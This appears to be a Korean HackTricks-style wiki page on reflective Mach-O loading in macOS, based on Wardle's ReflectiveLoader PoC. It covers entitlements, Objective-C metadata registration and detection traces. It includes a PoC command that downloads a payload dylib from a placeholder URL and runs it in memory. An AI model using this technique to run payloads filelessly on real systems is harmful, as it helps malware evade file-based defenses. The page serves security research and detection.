# <span class="translation-source-anchor" id="reflective-mach-o-loading-on-macos"></span>macOS에서의 리플렉티브 Mach-O 로딩

{{#include ../../../banners/hacktricks-training.md}}

리플렉티브 로더는 이미 자체 프로세스에 있는 바이트에서 Mach-O 이미지를 매핑한 다음, 시스템 로더에 페이로드 파일을 열도록 요청하지 않고 링크하고 초기화 함수를 실행합니다. 이는 **프로세스 내부 코드 실행**이지, 권한 상승이나 원격 프로세스 주입 기법이 아닙니다.<sup>[[2]](#references)</sup>

최신 macOS에서 기존의 `NSCreateObjectFileImageFromMemory`/`NSLinkModule` 경로는 이미지를 디스크에 기록합니다. ReflectiveLoader는 대신 Apple의 구형 dyld 로딩 코드를 포함합니다. Wardle은 macOS 15 및 26에서 이를 시연했습니다.<sup>[[2]](#references)[[3]](#references)</sup>

로더가 Hardened Runtime을 사용하는 경우, 서명되지 않은 인메모리 코드에는 `com.apple.security.cs.allow-unsigned-executable-memory` 또는 `com.apple.security.cs.disable-executable-page-protection` 같은 실행 메모리 예외가 필요합니다. 그렇지 않으면 코드 서명 적용으로 인해 실행이 차단됩니다. 이는 로더의 서명 제약이지 권한 상승 기법이 아닙니다. [macOS 권한 설정 참조](../macos-security-protections/macos-dangerous-entitlements.md#comapplesecuritycsallow-unsigned-executable-memory)를 확인하세요.<sup>[[2]](#references)</sup>

PoC를 실행하려면 원시 Mach-O **번들, 프레임워크 또는 dylib**를 제공하는 URL을 지정하세요. 해당 `main.mm`은 다운로드 데이터가 비어 있으면 거부하며, `LC_DYLD_CHAINED_FIXUPS`를 사용하는 페이로드는 지원하지 않는다고 명시합니다. 로컬 경로명도 사용할 수 있지만, 이 입력 방식은 파일을 사용하지 않는 워크플로가 아닙니다. URL 방식은 바이트를 `NSData`로 읽어 버퍼와 길이를 `custom_dlopen_from_memory`에 전달합니다.<sup>[[4]](#references)</sup>

```bash
./PoC 'https://example.invalid/payload.dylib'
```

포함된 로더는 `ImageLoaderMachO::instantiateFromMemory`를 호출한 다음 `image->link`을 호출합니다. Objective-C 메타데이터는 **링크한 뒤, 실행하는** `image->runInitializers` 전에 등록됩니다. 이 단계에서 생성자가 실행됩니다.<sup>[[5]](#references)</sup> 등록하지 않으면, Objective-C 메시지를 보내는 생성자는 `unrecognized selector sent to instance` 오류를 일으킬 수 있습니다.<sup>[[3]](#references)</sup> [dyld의 일반적인 이미지 로딩 흐름](macos-library-injection/macos-dyld-process.md#flow)을 참조하고, [Mach-O 섹션 참조](../macos-files-folders-and-binaries/universal-binaries-and-mach-o-format.md#objective-c-common-sections)도 확인하세요.

## <span class="translation-source-anchor" id="activating-objective-c-metadata"></span>Objective-C 메타데이터 활성화

일반적인 dyld 로딩과 달리, 구형 이미지 로더를 포함해도 페이로드의 Objective-C 메타데이터를 `libobjc`에서 자동으로 사용할 수 있게 되지는 않습니다.<sup>[[3]](#references)</sup> LLVM JIT 방식을 적용한 코드는 매핑된 `__DATA` 및 `__DATA_CONST` Objective-C 섹션을 검색한 뒤, 생성자가 실행되기 전에 다음 단계를 수행합니다.<sup>[[1]](#references)[[5]](#references)[[6]](#references)</sup>

1. `__objc_selrefs`를 `sizeof(SEL)` 단위로 순회합니다. null이 아닌 각 셀렉터의 이름을 `sel_getName`으로 가져와 `sel_registerName`에 전달하고, 섹션의 포인터를 정규 `SEL`로 바꿉니다.
2. `__objc_classlist`에서 클래스를 수집하고, 상위 클래스 의존성을 먼저 해결한 다음 `objc_readClassPair`로 등록합니다.
3. `__objc_classrefs` 및 `__objc_superrefs`의 참조를 등록된 클래스 또는 메타클래스로 다시 쓰고, `__objc_catlist`의 카테고리 메서드를 연결합니다.

예를 들어, `ObjCRuntime.cpp`의 셀렉터 수정 코드는 다음과 같습니다.<sup>[[6]](#references)</sup>

```objectivec
for (uint8_t *cursor = sectionStart;
     cursor < sectionStart + selRefsSectionSize;
     cursor += sizeof(SEL)) {
    SEL *selector = (SEL *)cursor;
    if (*selector == NULL) continue;
    *selector = sel_registerName(sel_getName(*selector));
}
```

이 PoC는 내부 Objective-C 런타임 동작에 의존하며 모든 Mach-O 형식 기능을 지원하지 않으므로, 등록 코드는 범용으로 바로 사용할 수 있는 로더가 아니라 구현 참고 자료입니다.<sup>[[1]](#references)[[4]](#references)[[6]](#references)</sup> 페이로드에서 정의한 클래스뿐 아니라 참조하는 Apple 클래스와 메서드도 등록해야 합니다. 또한 페이로드에서 정의한 클래스도 등록해야 합니다.<sup>[[3]](#references)</sup>

작성자의 테스트에서는 반사적으로 로드된 이미지가 `dyld_all_image_infos`에 나타나지 않습니다. 대신 이름 없는 실행 가능 메모리 매핑이 `dylib` 영역으로 `vmmap`에 표시될 수 있으며, 샘플링된 프레임은 `<unknown binary>`로 표시될 수 있습니다. 이는 이 로더에 대한 확실한 귀속 근거가 아니라 점검을 위한 단서이며, 다른 프로세스의 태스크 정보에 접근하려면 특정 권한이 필요합니다. 프로세스 접근 제약에 대해서는 [macOS 메모리 덤프](../macos-files-folders-and-binaries/macos-memory-dumping.md)를 참조하세요.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [macOS의 LLVM JIT, Objective-C 및 Swift: 지식 덤프](https://stanislaw.github.io/2018-09-03-llvm-jit-objc-and-swift-knowledge-dump.html)
- [2] [macOS에서 반사적 코드 로딩 복원하기(1부)](https://objective-see.org/blog/blog_0x7C.html)
- [3] [macOS에서 반사적 코드 로딩 복원하기(2부)](https://objective-see.org/blog/blog_0x82.html)
- [4] [ReflectiveLoader PoC main.mm](https://github.com/pwardle/ReflectiveLoader/blob/main/PoC/PoC/main.mm)
- [5] [ReflectiveLoader custom_dlfcn.cpp](https://github.com/pwardle/ReflectiveLoader/blob/main/loader/src/custom_dlfcn.cpp)
- [6] [ReflectiveLoader ObjCRuntime.cpp](https://github.com/pwardle/ReflectiveLoader/blob/main/loader/src/ObjCRuntime.cpp)
